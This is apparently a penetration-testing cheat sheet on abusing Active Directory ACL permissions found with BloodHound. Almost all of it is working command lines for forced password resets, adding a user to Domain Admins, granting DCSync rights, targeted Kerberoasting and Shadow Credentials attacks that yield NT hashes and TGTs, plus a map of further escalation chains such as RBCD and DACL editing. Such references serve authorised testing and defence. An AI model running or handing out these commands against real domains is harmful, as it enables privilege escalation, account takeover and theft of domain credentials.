---
title: ACL abuse
description: "Abuse BloodHound ACL edges: forced password resets, group membership, DCSync rights, targeted Kerberoasting, and Shadow Credentials."
status: unverified
origin: privilege-escalation/active-directory-privesc.md §9, §18
related:
  - active-directory/delegation-and-coercion
  - active-directory/roasting
sources:
  - bloodhound
---

## ACL / object abuse (BloodHound edges)

```text
GenericAll / GenericWrite / WriteDACL / WriteOwner / Owns  → escalate on the object.
```
```bash
# Force password reset (GenericAll/ForceChangePassword over a user)
net rpc password "TARGET_USER" "NewPass123!" -U DOMAIN/USER%PASS -S DC_IP
pth-net rpc password ...                         # with a hash
# PowerView equivalents
PS> Set-DomainUserPassword -Identity victim -AccountPassword (ConvertTo-SecureString 'P@ss' -AsPlainText -Force)

# Add self to a group (GenericWrite/WriteMembers over group)
net rpc group addmem "Domain Admins" USER -U DOMAIN/USER%PASS -S DC_IP
PS> Add-DomainGroupMember -Identity 'Domain Admins' -Members USER

# WriteDACL over domain → grant yourself DCSync
PS> Add-DomainObjectAcl -TargetIdentity "DC=corp,DC=local" -PrincipalIdentity USER -Rights DCSync

# Targeted Kerberoast via GenericWrite (set SPN, roast, remove SPN)
targetedKerberoast.py -d DOMAIN -u USER -p PASS

# Shadow Credentials (GenericWrite/AddKeyCredentialLink over user/computer)
pywhisker -d DOMAIN -u USER -p PASS --target VICTIM --action add
certipy auth -pfx VICTIM.pfx -dc-ip DC_IP        # → NT hash / TGT
```

## ACL edges — quick abuse map

```text
ForceChangePassword  -> net rpc password / Set-DomainUserPassword
AddMember/WriteSPN   -> add to group / targetedKerberoast
GenericWrite(user)   -> shadow creds (pywhisker) or SPN -> kerberoast
GenericWrite(computer)/WriteDACL -> RBCD (addcomputer + rbcd + getST)
WriteOwner           -> owneredit.py -> dacledit.py -> GenericAll
AddKeyCredentialLink -> shadow creds -> certipy auth -> hash/TGT
Owns/WriteDACL(domain)-> grant DCSync (dacledit / Add-DomainObjectAcl)
```
